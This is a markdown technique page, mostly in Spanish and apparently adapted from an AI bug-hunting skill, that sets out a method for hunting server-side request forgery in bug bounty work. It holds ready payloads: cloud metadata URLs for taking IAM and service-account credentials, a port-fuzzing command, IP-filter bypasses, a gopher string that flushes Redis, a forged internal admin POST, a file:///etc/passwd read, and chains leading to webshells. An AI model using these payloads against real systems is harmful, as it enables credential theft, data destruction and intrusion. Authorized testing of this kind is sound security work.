---
title: Web Hunting — SSRF
slug: web-hunt-ssrf
category: techniques
updated: 2026-11-10
summary: "SSRF hunting methodology: OOB-or-nothing gate, IMDSv1/GCP/K8s targets, bypass cheatsheet, per-parameter isolation rule"
tags: [web, ssrf, oob, cloud, imds, bypass, bug-bounty]
sensitive: false
---
<!-- Adapted from Claude-BugHunter (CC BY 4.0) — https://github.com/elementalsouls/Claude-BugHunter -->

# Web Hunting — SSRF

## When to use
Objetivo tiene features que originan HTTP requests: webhooks, "preview URL", importar-desde-URL,
avatares remotos, render PDF/HTML, health-checks internos. Profundizar aquí cuando `web-app-attacks`
identifica el parámetro pero no agota el impacto.

**OOB-or-Nothing gate:** si no podés capturar una petición OOB (DNS/HTTP ping-back a tu listener),
no tenés un finding — tenés una hipótesis. Confirmá OOB primero; el resto son bypasses y chains.

## Key facts / commands

### Listener OOB propio (nunca Burp Collaborator de terceros — logs del target)
```bash
python3 -m http.server 8000     # captura path + headers
# o interactsh-client si necesitás DNS-callback
interactsh-client -v
```

### Targets de alto valor
```bash
# AWS IMDSv1 — credenciales de rol IAM
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME

# GCP metadata
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
# Header obligatorio: Metadata-Flavor: Google

# K8s API (desde un pod)
https://kubernetes.default.svc/api/v1/namespaces/default/secrets

# Servicios internos vía fuzzing de puerto
seq 1 65535 > ports.txt
ffuf -w ports.txt:FUZZ -u "http://TARGET/fetch?url=http://127.0.0.1:FUZZ/" -fr "Connection refused"
```

### Bypass de filtros IP
```
127.0.0.1  →  127.1  |  0177.0.0.1  |  2130706433 (decimal)  |  [::1] (IPv6)
169.254.x  →  dominio propio que resuelve a 169.254.169.254 (DNS rebinding)
           →  redirect HTTP 302 desde tu host hacia la IP interna
```

### Esquemas alternativos
```
gopher://internal-host:6379/_FLUSHALL\r\n   # Redis via gopher
file:///etc/passwd
dict://127.0.0.1:11211/stats               # Memcached
```

### Gopher — forjar POST interno (doble URL-encode antes de enviar)
```
gopher://127.0.0.1:80/_POST%20/admin.php%20HTTP%2F1.1%0D%0AHost:%20127.0.0.1%0D%0AContent-Length:%2013%0D%0AContent-Type:%20application/x-www-form-urlencoded%0D%0A%0D%0Aadminpw%3Dadmin
```

## Gotchas
- **Por-parámetro obligatorio.** Testear parámetros de a uno — batch testing hace el finding
  no-atribuible (no podés demostrar cuál lo causó).
- IMDSv2 (AWS) requiere un token pre-obtenido via PUT a `/latest/api/token`; IMDSv1 no.
- Filtros de `localhost` / `127.0.0.1` suelen dejarse pasar por el alias decimal o IPv6.
- DNS rebinding funciona aunque el filtro valide el hostname antes del request — la resolución
  cambia después de la validación.
- Si la respuesta es vacía pero el OOB llegó: SSRF ciego confirmado — escalá a cadenas
  (RCE via Gopher/Redis, robo de credenciales cloud).

## Cadenas de alto impacto
- SSRF → IMDSv1 → credenciales IAM → AWS CLI lateral movement
- SSRF → K8s API → secrets dump → cluster takeover
- SSRF → Redis/Memcached via Gopher → escribir webshell o envenenar caché
- SSRF fetch hecho por `wget`/`curl` en la docroot → el sink renombra/trunca el nombre y salta la
  whitelist de extensión → webshell → `wget-name-truncation-upload-bypass`
- Primitiva de bytes crudos a host:puerto (debug/port-tester) → FTP pasivo, SMTP interno, Kafka
  Produce a mano → `ssrf-raw-tcp-internal-protocols`

## Referencias
- Relacionado: `web-app-attacks`, `web-hunt-idor`, `web-hunt-graphql`, `file-inclusion`, `network-pivoting`, `copyparty-path-traversal-cve-2023-37474`, `wget-name-truncation-upload-bypass`, `ssrf-raw-tcp-internal-protocols`
- Fuente: Claude-BugHunter `skills/hunt-ssrf/SKILL.md` (CC BY 4.0)
